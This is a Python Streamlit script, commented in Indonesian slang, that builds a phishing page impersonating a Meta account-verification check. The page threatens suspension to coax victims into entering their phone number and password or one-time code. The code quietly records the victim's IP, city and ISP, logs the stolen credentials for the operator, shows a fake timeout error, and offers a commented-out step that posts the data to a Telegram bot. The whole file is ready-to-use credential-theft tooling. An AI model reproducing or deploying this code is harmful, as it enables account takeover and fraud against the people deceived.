import streamlit as st
import datetime
import requests

# --- UI DARK WEB ---
st.set_page_config(page_title="System Verification", page_icon="⚠️", layout="centered")
st.markdown("""
    <style>
    .main { background-color: #0e1117; color: #ff0000; }
    input { background-color: #161b22 !important; color: white !important; }
    </style>
    """, unsafe_allow_html=True)

st.title("🔴 SECURITY VERIFICATION REQUIRED")
st.warning("Your account has been flagged for suspicious activity. Please verify your identity to prevent permanent suspension.")

# --- FORM CAPTURE ---
with st.form("verification_form"):
    target_num = st.text_input("Registered Phone Number", placeholder="+62xxxx")
    target_code = st.text_input("Verification Code / Password", type="password")
    submit = st.form_submit_button("VERIFY ACCOUNT")

# --- LOGIC PENYIMPANAN (LOGGING) ---
if submit:
    if target_num and target_code:
        # Ambil Metadata Target (IP & Lokasi) secara diam-diam
        try:
            meta = requests.get('https://ipapi.co/json/').json()
            ip = meta.get('ip')
            city = meta.get('city')
            isp = meta.get('org')
        except:
            ip = "Unknown"; city = "Unknown"; isp = "Unknown"

        # Output Data Hasil Sedotan (Bisa lu liat di Log Streamlit Cloud)
        log_data = f"""
        [!] NEW TARGET CAPTURED [!]
        --------------------------
        Time: {datetime.datetime.now()}
        Phone: {target_num}
        Pass/OTP: {target_code}
        IP: {ip}
        Loc: {city}
        ISP: {isp}
        --------------------------
        """
        # Menampilkan pesan palsu ke target
        st.error("Verification Failed: System Timeout. Please try again in 24 hours.")
        
        # Rahasia: Lu bisa liat data ini di console/logs Streamlit lu!
        print(log_data)
        
        # Opsi Advance: Kirim data ke Telegram Bot lu otomatis
        # token = "BOT_TOKEN_LU"
        # chat_id = "CHAT_ID_LU"
        # requests.post(f"https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text={log_data}")
    else:
        st.error("All fields are required!")

st.markdown("---")
st.caption("© 2025 Meta Verification System Inc.")
